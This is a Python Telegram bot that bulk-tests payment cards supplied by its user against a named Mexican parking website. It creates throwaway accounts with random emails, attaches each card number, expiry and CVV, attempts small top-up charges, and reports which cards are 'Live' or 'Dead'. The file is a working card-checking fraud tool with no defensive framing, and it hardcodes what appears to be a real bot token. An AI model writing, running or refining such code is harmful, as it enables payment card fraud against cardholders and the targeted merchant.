import logging
import os
import random
import string
import time
from concurrent.futures import ThreadPoolExecutor, as_completed

import requests
import telebot
from bs4 import BeautifulSoup

# --- CONFIGURACIÓN FINAL PARK INDE ---
BOT_TOKEN = os.getenv(
    "BOT_TOKEN", "9254046783:AAHqk2QMNCHzw4AGF_EMcgVTDe1k8kkwMgM"
)
DOMAIN = "https://park.inde.com.mx"
MAX_WORKERS = 5

logging.basicConfig(
    level=logging.INFO, format="%(asctime)s - %(levelname)s - %(message)s"
)
logger = logging.getLogger(__name__)


class ParkINDEMassBot:
    def __init__(self):
        self.pool = []
        self._init_pool()

    def _init_pool(self):
        for i in range(10):
            s = requests.Session()
            try:
                s.get(DOMAIN, headers={"User-Agent": "Mozilla/5.0"}, timeout=10)
            except Exception:
                pass
            ua = "Mozilla/5.0 (Linux; Android 10)"
            self.pool.append(
                {
                    "idx": i,
                    "sesion": s,
                    "uas": [ua, "Chrome/Windows"],
                    "lastuse": time.time(),
                }
            )

    def _next_acct(self):
        self.pool.sort(key=lambda k: k["lastuse"])
        if not self.pool:
            return None
        acc = self.pool.pop(0)
        acc["lastuse"] = time.time()
        return acc

    def _gen_random_data(self):
        chars = string.ascii_lowercase + string.digits
        email = "".join(random.choice(chars) for _ in range(8)) + "@gmail.com"
        name = "Usuario " + str(random.randint(1000, 9999))
        return {"email": email, "nombre": name}

    def charge_card_via_web_flow(self, carta, mes, ano, cvv, importe=50):
        acct = self._next_acct()
        if not acct:
            return {"estado_oper": "error", "mensaje_servicio": "Pool agotado"}

        sesion = acct["sesion"]
        ini_tiempo = time.time()
        status = "unknown"
        rep_msg = ""
        ult4 = carta[-4:] if len(carta) >= 4 else "?"

        try:
            data_cuenta = self._gen_random_data()

            # 1. LOGIN / REGISTRO
            resp_login = sesion.get(f"{DOMAIN}/login", timeout=15)
            soup_login = BeautifulSoup(
                resp_login.content.decode("utf-8", errors="ignore"), "html.parser"
            )
            tag_csrf = soup_login.find("input", {"name": "_csrfToken"})
            csrf_token = tag_csrf["value"] if tag_csrf else ""

            payload_login = {
                "_csrfToken": csrf_token,
                "email": data_cuenta["email"],
                "password": "123456",
                "rememberMe": "on",
            }

            cab_login = {
                "X-Requested-With": "XMLHttpRequest",
                "Cookie": "; ".join([f"{c.name}={c.value}" for c in sesion.cookies]),
                "User-Agent": "Mozilla/5.0 (X11; Linux x86_64)",
            }

            sesion.post(
                f"{DOMAIN}/auth/login",
                data=payload_login,
                headers=cab_login,
                timeout=15,
            )

            # 2. ASOCIAR TARJETA
            resp_agregar = sesion.get(f"{DOMAIN}/metodo-de-pago/agregar", timeout=15)
            soup_add = BeautifulSoup(
                resp_agregar.content.decode("utf-8", errors="ignore"), "html.parser"
            )
            tag_csrf_add = soup_add.find("input", {"name": "_csrfToken"})
            csrf_token_add = tag_csrf_add["value"] if tag_csrf_add else ""

            params_tarjeta = {
                "_csrfToken": csrf_token_add,
                "nombreTarjeta": "Mastercard Cliente",
                "tipoTarjeta": "CARDS",
                "num": carta.replace(" ", ""),
                "mesExpiracion": int(mes),
                "anoExpiracion": ano[2:].zfill(2),
                "codigoCVV": cvv,
                "descripcion": "Cliente Nuevo",
            }

            cab_tarjeta = {
                "X-Requested-With": "XMLHttpRequest",
                "Cookie": "; ".join([f"{c.name}={c.value}" for c in sesion.cookies]),
                "User-Agent": "Mozilla/5.0 (X11; Linux x86_64)",
            }

            sesion.post(
                f"{DOMAIN}/rest/card/addCard",
                data=params_tarjeta,
                headers=cab_tarjeta,
                timeout=15,
            )

            # 3. CARGA DE SALDO (CORREGIDO PARA EVITAR CSRF MISMATCH)
            resp_balance_page = sesion.get(f"{DOMAIN}/balance", timeout=15)
            soup_balance = BeautifulSoup(
                resp_balance_page.content.decode("utf-8", errors="ignore"),
                "html.parser",
            )
            tag_csrf_balance = soup_balance.find("input", {"name": "_csrfToken"})
            csrf_token_final = (
                tag_csrf_balance["value"] if tag_csrf_balance else csrf_token_add
            )

            body_cargo = {
                "_csrfToken": csrf_token_final,
                "valorMontaRecarga": str(importe),
                "recargaSeleccion": "personalizada",
            }

            req_headeres_extra = cab_tarjeta.copy()
            r_resul = sesion.post(
                f"{DOMAIN}/balance",
                json=body_cargo,
                headers=req_headeres_extra,
                timeout=15,
            )

            if r_resul.status_code == 200 and (
                "exitoso" in r_resul.text.lower()
                or "confirma" in r_resul.text.lower()
            ):
                status = "success"
                rep_msg = "Pago confirmado por sistema"
            elif "error" in r_resul.text.lower():
                status = "failed"
                rep_msg = r_resul.text[:150]
            else:
                status = "unknown"
                rep_msg = (
                    "Estado no claro"
                    if len(r_resul.text) < 10
                    else r_resul.text[:100]
                )

        except Exception as exep:
            status = "failed"
            base_msg = rep_msg if rep_msg else str(exep)
            rep_msg = f"{base_msg}, falló el escaneo"

        duracion_segundos = round(time.time() - ini_tiempo, 1)

        d_resp = {
            "estado_oper": status,
            "mensaje_servicio": rep_msg,
            "tiempo_real_duran": f"{round(duracion_segundos)}segundo(s)",
            "tarjetacuatro": ult4,
            "monto": importe,
        }

        return d_resp

    def proc_arch(self, txt_cuerpo_raw, amount):
        ls_respuestas = []
        lista_cartas = txt_cuerpo_raw.strip().splitlines()
        fvs_mapa = {}

        with ThreadPoolExecutor(max_workers=MAX_WORKERS) as exec_pool:
            for linea in [f.strip() for f in lista_cartas if f.strip()]:
                fParts = linea.split("|") if "|" in linea else linea.split(",")
                if len(fParts) < 4:
                    continue

                fc_num, fme, larye, cvc = [p.strip() for p in fParts[:4]]
                lCobrado = exec_pool.submit(
                    self.charge_card_via_web_flow, fc_num, fme, larye, cvc, amount
                )
                fvs_mapa[lCobrado] = linea

            for trabajo_completado in as_completed(fvs_mapa.keys()):
                filaInfo = fvs_mapa.get(trabajo_completado)
                resultado_objeto = trabajo_completado.result()
                registro_finalizado = dict(resultado_objeto, origLine=filaInfo)
                ls_respuestas.append(registro_finalizado)

        return ls_respuestas


######################################################################
################## LÓGICA EXTERNA PARA TELEGRAM ####################

app_telebot = telebot.TeleBot(BOT_TOKEN)
user_selected_amount = {}


###########################################
## Formateador visual respuestas ##
#####################################################


def construir_salida_grafica(detalles_generales, etiqueta_origen):
    estado = detalles_generales.get("estado_oper")
    if estado == "success":
        emoji = "[VERDE OK]"
    elif estado == "failed":
        emoji = "[ROJO FALLO]"
    else:
        emoji = "[AMBER PENDIENTE]"

    mensaje_op = detalles_generales.get("mensaje_servicio", "").replace('"', "")
    tiempo = detalles_generales.get("tiempo_real_duran", "?")
    monto = detalles_generales.get("monto", 50)

    return (
        f"{emoji}_OPERACION · ESTADO ACTUALMENTE:{estado} "
        f"💳 DATOSTARJETA: {etiqueta_origen} "
        f'💰 VALORAPORTADA: "${monto} PESOS_MEX$" '
        f"🏛️ ORIGEN_BANCARIO: BANCO NO IDENTIFICADO_GERAL "
        f"🧾 SISTEMA_TECNOLOGICO: INSTITUCIO_DEPORTES_ESTATALES "
        f'🕒 TIEMPO_USADO: "{tiempo}" '
        f'🌍 OPERATIVO: "{mensaje_op}"\n'
        f'🗨️ ALERTAS/COMENTARIOS_DEL_PROCESAMIENTO:\n" MensajeDetallesAdicionalesInformativos "\n'
        f" 🎖️ © CERVANDO PRIORIDAD 1 C.D.P.S (CDPS009) "
    )


############################################################
############### FUNCIONES TELEGRAM ########################
##############################################################################


@app_telebot.message_handler(commands=["start"])
def saludarInicio(message):
    markup = telebot.types.ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    btn_auth = telebot.types.KeyboardButton("🔑 AUTH (Asociar)")
    btn_20 = telebot.types.KeyboardButton("💰 $20 MXN")
    btn_50 = telebot.types.KeyboardButton("💰 $50 MXN")
    btn_100 = telebot.types.KeyboardButton("💰 $100 MXN")
    btn_200 = telebot.types.KeyboardButton("💰 $200 MXN")
    markup.add(btn_auth, btn_20, btn_50, btn_100, btn_200)
    app_telebot.reply_to(message, "Selecciona una opción:", reply_markup=markup)


@app_telebot.message_handler(
    func=lambda msg: msg.text
    and msg.text
    in [
        "🔑 AUTH (Asociar)",
        "💰 $20 MXN",
        "💰 $50 MXN",
        "💰 $100 MXN",
        "💰 $200 MXN",
    ]
)
def handle_buttons(message):
    amount_map = {
        "🔑 AUTH (Asociar)": 50,
        "💰 $20 MXN": 20,
        "💰 $50 MXN": 50,
        "💰 $100 MXN": 100,
        "💰 $200 MXN": 200,
    }
    selected_amount = amount_map.get(message.text, 50)
    user_selected_amount[message.chat.id] = selected_amount

    app_telebot.send_message(
        message.chat.id,
        f"Mándame el archivo .txt o el texto con las tarjetas para cargar ${selected_amount} MXN.",
    )


def ejecutar_procesamiento(message, content, amount):
    app_telebot.send_message(
        message.chat.id,
        f"Procesando {len(content.splitlines())} tarjetas por ${amount} MXN... ⏳",
    )

    gestor_instancias_parking = ParkINDEMassBot()
    resultados = gestor_instancias_parking.proc_arch(content, amount)

    succ = sum(1 for r in resultados if r["estado_oper"] == "success")

    for res in resultados:
        output_text = construir_salida_grafica(res, res.get("origLine", ""))
        app_telebot.send_message(message.chat.id, output_text)

    app_telebot.send_message(
        message.chat.id,
        f"""📊 REPORTE FINAL · INDE · CHARGED ${amount} MXN
✅ Live: {succ} ❌ Dead: {len(resultados) - succ} 👤 User: CERVANDO PRIORIDAD 1 C.D.P.S (CDPS009) 🗯 G.T.A THE FATHERBOT 🗯""",
    )


@app_telebot.message_handler(func=lambda msg: msg.document is not None)
def handle_doc(message):
    file_info = app_telebot.get_file(message.document.file_id)
    downloaded_file = app_telebot.download_file(file_info.file_path)
    content = downloaded_file.decode("utf-8", errors="ignore")

    amount = user_selected_amount.pop(message.chat.id, 50)
    ejecutar_procesamiento(message, content, amount)


@app_telebot.message_handler(func=lambda msg: bool(msg.text))
def handle_text_cards(message):
    if message.chat.id not in user_selected_amount:
        return

    amount = user_selected_amount.pop(message.chat.id, 50)
    ejecutar_procesamiento(message, message.text, amount)


if __name__ == "__main__":
    logger.info("Iniciando bot de Telegram...")
    app_telebot.remove_webhook()
    app_telebot.polling(none_stop=True, interval=0, timeout=20)
